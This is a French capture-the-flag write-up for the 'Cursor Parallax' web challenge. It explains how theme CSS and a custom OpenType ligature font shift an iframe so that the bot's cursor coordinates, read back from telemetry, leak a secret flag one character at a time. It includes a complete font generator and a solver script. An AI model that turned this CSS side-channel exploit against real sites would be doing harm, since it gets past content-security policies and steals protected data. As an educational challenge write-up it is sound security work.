# Cursor Parallax — web (id 69, dynamic)

> our editorial team swears the review workspace is airtight
> they took the scripting out and blocked every outbound request, so what is left to go wrong

**Auteur :** opxp
**Type :** dynamic (deux origines : studio et player)
**URLs :**
- https://web-cursor-parallax.challenges.bsides.shellmates.club
- https://player-web-cursor-parallax.challenges.bsides.shellmates.club
**Fichier :** `dist.zip` (code source complet de l'application)

L'application « Atlas Studio » permet de créer des vidéos, d'uploader des assets, de définir un thème CSS et de demander une revue éditoriale. Pour chaque demande, un bot Playwright ouvre la page de modération avec un cookie `atlas_reviewer`, affiche un iframe du player et interagit avec la page. L'énoncé insiste sur deux protections : les scripts sont bloqués par CSP et les requêtes sortantes sont interdites. Il reste pourtant un canal : le CSS du thème, contrôlé par l'utilisateur, et la télémétrie légitime du player.

## Où se cache le flag et ce que l'on contrôle

Dans `app/app.py`, la route `/moderation/<job_id>` rend `templates/moderation.html` avec `flag=FLAG`. Le template place le flag directement comme texte dans `.audit-mark` :

```html
<aside class="review-audit">
  <div class="audit-inner">
    <span class="audit-label">Audit reference</span>
    <span class="audit-mark">{{flag}}</span>
    <span class="audit-note">For internal review</span>
  </div>
</aside>
```

La page de modération charge deux feuilles de style :

```html
<link rel="stylesheet" href="/static/moderation.css">
<link rel="stylesheet" href="/assets/theme/{{video.id}}.css">
```

La seconde est le thème CSS arbitraire que le créateur de la vidéo peut enregistrer via `POST /studio/videos/<id>/theme`. La CSP de modération interdit les scripts et les connexions sortantes :

```text
default-src 'none'; script-src 'none'; style-src 'self'; font-src 'self';
img-src 'self'; connect-src 'none'; ... frame-src http://player:8001;
```

Mais `style-src 'self'` et `font-src 'self'` autorisent tout de même les ressources de l'origine studio. On peut donc charger nos propres polices via `@font-face` depuis `/assets/<video_id>/...`, sans violer la CSP.

## Le canal de fuite : le curseur vu par le player

Le bot ouvre la page de modération, qui contient un iframe vers le player (`/embed/<video_id>?ticket=...`). Le player (`app/player.py`) accepte les télémétries `POST /telemetry`. Pour un job de revue (`job != 'public'`), seuls les événements `load` et `move` sont enregistrés ; les autres renvoient `204` sans insertion. Les coordonnées `(x, y)` d'un événement `move` sont celles du curseur relatives à l'iframe du player.

Les déplacements du bot sont toujours les mêmes à l'écran :

```python
await page.mouse.move(146, 174)
await page.mouse.move(926, 463, steps=24)
await page.mouse.move(900, 466, steps=7)
await page.mouse.click(900, 466)
```

Le dernier `pointermove` et le clic dans l'iframe se produisent donc aux coordonnées écran `(900, 466)`. Si l'iframe est décalé horizontalement de `iframe_x`, le player enregistre approximativement :

```text
cursor_x ≈ 900 - iframe_x      cursor_y ≈ 466 - 324.5 = 142
```

Ces événements sont ensuite lisibles par le propriétaire de la vidéo via l'export CSV `GET /api/studio/videos/<id>/events.csv?job=<job_id>`. C'est notre canal de sortie : aucune requête sortante n'est nécessaire, on se contente de relire les analytics légitimes de notre propre vidéo.

## Transformer une propriété du texte en position d'iframe

Pourquoi le thème peut-il déplacer l'iframe en fonction du flag ? Dans la mise en page d'origine, `.review-workspace` est un conteneur flex et `.review-audit`, qui contient le flag, est un élément flex `0 0 auto`. Sa largeur est donc celle de son contenu, et l'iframe vient juste après. En changeant la police utilisée par `.audit-mark`, on peut choisir la largeur rendue du flag. On transforme ainsi une propriété du texte secret — le caractère qui suit un préfixe connu — en largeur en pixels, puis en position d'iframe, puis en coordonnée de curseur lisible dans notre CSV d'analytics.

Le mécanisme de mesure repose sur les ligatures OpenType. On génère un TTF sur mesure avec les propriétés suivantes :

- tous les glyphes de base (`a`..`z`, `0`..`9`, `_`, `{`, `}`) ont une avance nulle ;
- pour un préfixe connu `P` et chacun des 38 caractères candidats `c` (`a-z`, `0-9`, `_`, `}`), on définit une ligature OpenType `P+c → lig_i` ;
- le glyphe `lig_i` a une avance de `20 + 12*i` pixels à `font-size: 16px`.

Ainsi, pour le vrai flag commençant par `shellmates{...}`, seule la ligature correspondant au vrai caractère suivant se déclenche. La largeur totale de `.audit-mark` vaut exactement `20 + 12*i` pixels, les autres caractères ayant une avance nulle. Le thème envoyé pour la revue est le suivant :

```css
.review-audit { padding-left: 260px !important; }
.audit-inner { padding-right: 0 !important; }
.audit-label, .audit-note { display: none !important; }
.audit-mark { font-family: LeakFont !important; font-size: 16px !important; white-space: nowrap !important; }
```

Avec la géométrie mesurée dans Chromium (viewport 1280×800), on obtient :

```text
iframe_x = 336 + largeur_du_flag
cursor_x = 900 - iframe_x = 564 - (20 + 12*i) = 544 - 12*i
```

Chaque revue donne donc un entier `i`. On ajoute `CANDS[i]` au préfixe connu, on régénère la police pour le nouveau préfixe, et on recommence jusqu'à tomber sur `}`.

## La boucle de revue

Deux scripts suffisent. `challenges/web/cursor-parallax/make_leak_font.py` génère le TTF avec les ligatures OpenType à l'aide de `fontTools` et `feaLib` ; `challenges/web/cursor-parallax/cursor_solve.py` se connecte au studio, crée ou réutilise la vidéo, upload `probe.ttf` à chaque étape, soumet une revue, attend la fin du job, lit le CSV de télémétrie et décode le caractère.

Le déroulé d'une revue est le suivant :

1. `build(prefix, CANDS, "probe.ttf")` génère la police pour le préfixe courant.
2. `POST /studio/videos/<id>/assets` (multipart) remplace `probe.ttf`.
3. `POST /studio/videos/<id>/submit` crée un job de revue.
4. Le script attend `status == "done"` via `GET /api/studio/videos/<id>/reviews`.
5. `GET /api/studio/videos/<id>/events.csv?job=<job>` renvoie les événements ; l'événement `move` du clic a un `cursor_x` dans `{544 - 12*i}`.
6. On calcule `i = round((544 - x) / 12)` pour obtenir le caractère suivant.

Un extrait de sortie réelle montre la progression :

```text
[*] start prefix: shellmates{
    x=316 y=142 -> index 19 -> 't'
    x=460 y=142 -> index 7  -> 'h'
    x=196 y=142 -> index 29 -> '3'
    x=112 y=142 -> index 36 -> '_'
    ...
    x=100 y=142 -> index 37 -> '}'
[+] FLAG: shellmates{th3_curs0r_kn0ws_th3_w4y}
```

Le préfixe initial `shellmates{` est connu, le reste est extrait caractère par caractère. Les résidus de décodage sont exactement nuls (`(544 - x) - 12*idx = 0`), et la dernière revue décode bien `}` à l'index 37, ce qui referme le flag. Le quota de 80 revues par compte est largement suffisant pour un flag d'une quarantaine de caractères, à condition de prévoir des retries : les interactions avec le bot et l'API sont lentes et parfois coupées par le réseau. Le fichier `cursor_account.json` fourni dans le dossier contient le compte et l'identifiant de vidéo déjà utilisés.

## Le script de génération de police

```python
#!/usr/bin/env python3
"""Generate a TTF whose total advance width encodes which candidate continues
a known prefix, via a long OpenType ligature per candidate."""
import sys
from fontTools.fontBuilder import FontBuilder
from fontTools.ttLib.tables._g_l_y_f import Glyph
from fontTools.feaLib.builder import addOpenTypeFeaturesFromString

CHARS = [chr(c) for c in range(ord('a'), ord('z')+1)] + [str(d) for d in range(10)] + ['_', '{', '}']
NAME = {c: ('g_' + c if c not in '{}' else ('g_lbrace' if c=='{' else 'g_rbrace')) for c in CHARS}

def build(prefix, candidates, path, base_px=20, step_px=12, font_px=16, upem=1000):
    glyphs = ['.notdef'] + [NAME[c] for c in CHARS]
    ligs = [f'lig_{i}' for i in range(len(candidates))]
    glyphs += ligs
    fb = FontBuilder(upem, isTTF=True)
    fb.setupGlyphOrder(glyphs)
    fb.setupCharacterMap({ord(c): NAME[c] for c in CHARS})
    glyf = {g: Glyph() for g in glyphs}
    fb.setupGlyf(glyf)
    hmtx = {g: (0, 0) for g in glyphs}
    for i, lig in enumerate(ligs):
        px = base_px + step_px * i
        units = round(px * upem / font_px)
        hmtx[lig] = (units, 0)
    fb.setupHorizontalMetrics(hmtx)
    fb.setupHorizontalHeader(ascent=800, descent=-200)
    fb.setupNameTable({'familyName': 'LeakFont', 'styleName': 'Regular',
                       'uniqueFontIdentifier': 'LeakFont-Regular',
                       'fullName': 'LeakFont Regular', 'psName': 'LeakFont-Regular',
                       'version': '1.0'})
    fb.setupOS2(sTypoAscender=800, sTypoDescender=-200, usWinAscent=800, usWinDescent=200)
    fb.setupPost()
    fb.setupMaxp()
    rules = []
    for i, cand in enumerate(candidates):
        seq = prefix + cand
        names = ' '.join(NAME[c] for c in seq)
        rules.append(f'  sub {names} by lig_{i};')
    fea = 'feature liga {\n' + '\n'.join(rules) + '\n} liga;\n'
    addOpenTypeFeaturesFromString(fb.font, fea)
    fb.save(path)
    return fea

if __name__ == '__main__':
    import base64, pathlib
    prefix = sys.argv[1]
    cands = list(sys.argv[2])
    out = sys.argv[3]
    fea = build(prefix, cands, out)
    print(f'wrote {out}: {len(cands)} candidates, prefix len {len(prefix)}')
    print(fea[:500])
```

## Le script complet

```python
#!/usr/bin/env python3
"""Cursor Parallax solver.

The editorial moderation page renders the flag as text inside .audit-mark and
loads the creator's theme CSS.  CSS cannot read text, but it can load a custom
font.  We make the rendered width of the flag encode which character follows a
known prefix: each candidate continuation is replaced by a distinct-width
ligature glyph.  The iframe that frames the player sits after the audit block,
so the iframe's x offset (and therefore the relative cursor coordinate the bot
reports through player telemetry) equals a fixed base minus the flag width.
Each review leaks one more character.  No flag is submitted anywhere.
"""
import base64, csv, io, json, os, re, sys, time
import requests, urllib3
urllib3.disable_warnings()
from make_leak_font import build

HERE = os.path.dirname(os.path.abspath(__file__))
APP = os.environ.get("CP_APP") or (sys.argv[1] if len(sys.argv) > 1 else "https://web-cursor-parallax.challenges.bsides.shellmates.club")
INFO = os.environ.get("CP_INFO", os.path.join(HERE, "cursor_account.json"))
CANDS = list("abcdefghijklmnopqrstuvwxyz0123456789_}")  # 38
ALPH = list("abcdefghijklmnopqrstuvwxyz0123456789_}")

info = json.load(open(INFO))
s = requests.Session(); s.verify = False

def req(method, path, **kw):
    last = None
    for attempt in range(10):
        try:
            return s.request(method, APP + path, timeout=20, **kw)
        except Exception as exc:
            last = exc
            try:
                s.close()
            except Exception:
                pass
            time.sleep(0.4 * (attempt + 1))
    raise last

r = req("POST", "/login", data={"username": info["user"], "password": info["pass"]}, allow_redirects=False)
assert r.status_code == 303, (r.status_code, r.text[:200])
VID = info["vid"]
STATE = os.path.join(HERE, "cursor_state.json")

def set_theme():
    theme = f'''@font-face{{font-family:LeakFont;src:url('/assets/{VID}/probe.ttf') format("truetype");font-display:block;}}
.review-audit{{padding-left:260px!important;}}
.audit-inner{{padding-right:0!important;}}
.audit-label,.audit-note{{display:none!important;}}
.audit-mark{{font-family:LeakFont!important;font-size:16px!important;line-height:28px!important;white-space:nowrap!important;}}
'''
    r = req("POST", f"/studio/videos/{VID}/theme", data={"theme": theme}, allow_redirects=False)
    assert r.status_code == 303, r.status_code

def upload_font(path):
    raw = open(path, "rb").read()
    r = req("POST", f"/studio/videos/{VID}/assets",
               files=[("files", ("probe.ttf", raw, "font/ttf"))], allow_redirects=False)
    assert r.status_code == 303, (r.status_code, r.text[:300])

def submit_and_wait():
    before = {j["id"] for j in req("GET", f"/api/studio/videos/{VID}/reviews").json()["jobs"]}
    r = req("POST", f"/studio/videos/{VID}/submit", allow_redirects=False)
    assert r.status_code == 303, (r.status_code, r.text[:200])
    jid = None
    for _ in range(100):
        time.sleep(0.25)
        jobs = req("GET", f"/api/studio/videos/{VID}/reviews").json()["jobs"]
        new = [j for j in jobs if j["id"] not in before]
        if new:
            jid = new[0]["id"]
            if new[0]["status"] in ("done", "failed"):
                assert new[0]["status"] == "done", new[0]
                return jid
    raise RuntimeError("review did not finish")

def moves_for(job):
    txt = req("GET", f"/api/studio/videos/{VID}/events.csv", params={"job": job}).text
    reader = csv.DictReader(io.StringIO(txt))
    out = []
    for row in reader:
        if row["event"] == "move" and row["cursor_x"] != "":
            out.append((int(row["cursor_x"]), int(row["cursor_y"])))
    return out

set_theme()
if os.environ.get("CP_PREFIX"):
    prefix = os.environ["CP_PREFIX"]
elif os.path.exists(STATE):
    prefix = json.load(open(STATE))["prefix"]
else:
    prefix = "shellmates{"
print("[*] start prefix:", prefix, "len", len(prefix))
while not prefix.endswith("}"):
    # regenerate font for this prefix
    build(prefix, CANDS, os.path.join(HERE, "probe.ttf"))
    upload_font(os.path.join(HERE, "probe.ttf"))
    job = submit_and_wait()
    moves = moves_for(job)
    print(f"[*] prefix len {len(prefix)} job {job} moves={moves}")
    # Final click is at (900,466) -> relative (x, 142).  Pick the move closest
    # to that click y, then decode x = 544 - 12*i.
    if not moves:
        raise RuntimeError("no move event for job " + job)
    moves_sorted = sorted(moves, key=lambda xy: abs(xy[1] - 142))
    x, y = moves_sorted[0]
    idx = round((544 - x) / 12)
    if not (0 <= idx < len(CANDS)):
        raise RuntimeError(f"decoded index out of range: x={x} idx={idx} moves={moves}")
    ch = CANDS[idx]
    print(f"    x={x} y={y} -> index {idx} -> {ch!r}  residual={(544 - x) - 12*idx:+.2f}")
    prefix += ch
    json.dump({"prefix": prefix}, open(STATE, "w"))
    print("[*] flag so far:", prefix)
    if prefix.endswith("}"):
        break
    time.sleep(0.1)

print("[+] FLAG:", prefix)
open(os.path.join(HERE, "cursor_flag.txt"), "w").write(prefix + "\n")
```

## Le flag

```text
shellmates{th3_curs0r_kn0ws_th3_w4y}
```
